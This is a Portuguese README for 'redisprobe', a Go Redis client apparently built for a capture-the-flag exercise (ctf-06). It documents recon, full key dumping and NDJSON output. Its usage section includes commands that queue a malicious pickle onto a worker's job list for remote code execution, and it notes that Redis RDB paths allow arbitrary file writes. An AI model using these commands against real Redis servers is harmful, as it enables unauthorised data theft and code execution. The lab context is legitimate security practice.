# redisprobe — cliente Redis (RESP) para recon e exploração

**Substitui:** `redis-cli` (ctf-06: `PING`/`INFO`/`KEYS`/`LRANGE`/`MONITOR` contra o
Redis do host em `172.18.0.1:6379`, alcançável só de dentro do container) e os scripts
`redis_cli.py` / `push_job.py`, que falavam RESP na mão.

**Por que existe:** o Redis crítico da ctf-06 estava **bound ao Docker bridge** — sem
`redis-cli` no container e inacessível de fora da VM. Um binário estático que fala RESP
resolve, roda em qualquer container e ainda enfileira payload binário sem depender de
Python.

## Build

```bash
cd programas/redisprobe && go build -o redisprobe .
```

## Compatibilidade com o redis-cli

- Comando avulso na mesma sintaxe: `redisprobe -H host -p 6379 KEYS '*'`.
- `-H/-host`, `-p/-port`, `-a/-pass`, `-n/-db` com o mesmo sentido; `-user` para ACL
  (Redis 6+). Sem `redis-cli`, os nomes longos evitam confusão.
- Entende **RESP2 e RESP3** (Redis 6/7/8), então funciona contra o alvo da ctf-06
  (redis 8.0.5) e versões antigas.
- `-cli` abre um shell interativo (um comando por linha, com aspas), como o `redis-cli`.

## O que ele faz além do redis-cli

| flag | uso |
|---|---|
| `-recon` | `PING` + `INFO` + `CONFIG GET dir`/`dbfilename`/`requirepass` + `ACL WHOAMI` + `DBSIZE` + amostra de chaves, tudo de uma vez |
| `-dump` | percorre **todas** as chaves via `SCAN` (não trava um Redis grande) e imprime o valor conforme o tipo (string/list/set/zset/hash/stream) |
| `-monitor` | stream do `MONITOR` — ver o worker consumindo a fila em tempo real |
| `-b64` | decodifica o **último argumento** de base64 para **bytes crus** antes de enviar — essencial para enfileirar um pickle malicioso (o vetor de RCE da ctf-06) |
| `-raw` | resposta sem formatação, para pipe |
| `-json` | saída NDJSON em stdout (um evento por linha), para consumo por outra ferramenta |

`-recon` termina lembrando que `CONFIG GET dir` + `dbfilename` revelam onde o RDB é
gravado — o caminho para o vetor "escrever arquivo arbitrário via Redis".

## Uso

```bash
redisprobe -h

# primeiro contato (ctf-06)
redisprobe -H 172.18.0.1 -recon

# comandos avulsos, como no redis-cli
redisprobe -H 172.18.0.1 KEYS '*'
redisprobe -H 172.18.0.1 LRANGE xg:jobs 0 -1

# despejar tudo
redisprobe -H 172.18.0.1 -dump

# enfileirar pickle malicioso: bytes crus decodificados de base64 (vetor da ctf-06)
redisprobe -H 172.18.0.1 RPUSH xg:jobs "$(base64 -w0 payload.pickle)" -b64
redisprobe -H 172.18.0.1 LRANGE pwn:out 0 -1

# acompanhar o worker
redisprobe -H 172.18.0.1 -monitor
```

## Saída NDJSON (`-json`)

`-json` **acrescenta** um modo: sem a flag, a saída de texto é exatamente a de sempre.
Com a flag, o stdout vira NDJSON puro (um evento por linha, escrito com flush a cada
evento) e o progresso continua no stderr. O contrato completo está em
[`../EVENTOS.md`](../EVENTOS.md).

```bash
redisprobe -H 172.18.0.1 -recon -json | jq -c .
redisprobe -H 172.18.0.1 -dump  -json | jq -c 'select(.kind=="loot")'
redisprobe -H 172.18.0.1 KEYS '*' -json    # a flag também vale depois do comando
```

Eventos emitidos:

| kind | quando |
|---|---|
| `begin` / `end` | sempre a primeira e a última linha — inclusive em erro (`ok:false` + `err`) e em Ctrl+C |
| `finding` | `redis-unauth` (`sev:high`) quando o servidor responde ao `PING` sem AUTH |
| `host` | `ip`, `os` e `redis_version` extraídos do `INFO server` |
| `loot` | uma por chave: no `-dump` com `preview` (e `bytes` quando o valor é escalar), no `-recon` só o nome e o tipo da amostra |
| `log` | respostas dos passos do `-recon`, linhas do `-monitor` e do `-cli`, que são fluxos interativos e não viram estrutura |

Exemplo real (contra um Redis local sem senha):

```
{"argv":["-H","127.0.0.1","-p","16379","-dump","-json"],"kind":"begin","start":"2026-07-26T21:52:31Z","tool":"redisprobe","v":1}
{"ftype":"redis-unauth","host":"127.0.0.1","kind":"finding","port":16379,"sev":"high","title":"Redis responde sem exigir AUTH","tool":"redisprobe"}
{"ip":"127.0.0.1","kind":"host","os":"Linux 6.14.0-34-generic x86_64","redis_version":"7.2.4","source":"redisprobe","tool":"redisprobe"}
{"bytes":19,"key":"app:flag","kind":"loot","preview":"HC{fake_local_only}","tool":"redisprobe","type":"string"}
{"count":5,"dur_ms":1,"kind":"end","ok":true,"tool":"redisprobe"}
```

Campo que a ferramenta não sabe é **omitido**, nunca zerado: ausência significa
desconhecido, e um `0` falso viraria fato errado propagado adiante. Por isso `bytes` só
sai em valor escalar, e o `finding` de acesso aberto não sai quando `-a`/`-user` foi usado.

O `-b64` é o detalhe que os scripts Python originais existiam para resolver: RESP precisa
do valor em bytes crus, e o pickle tem bytes fora do ASCII. Aqui basta passar em base64.
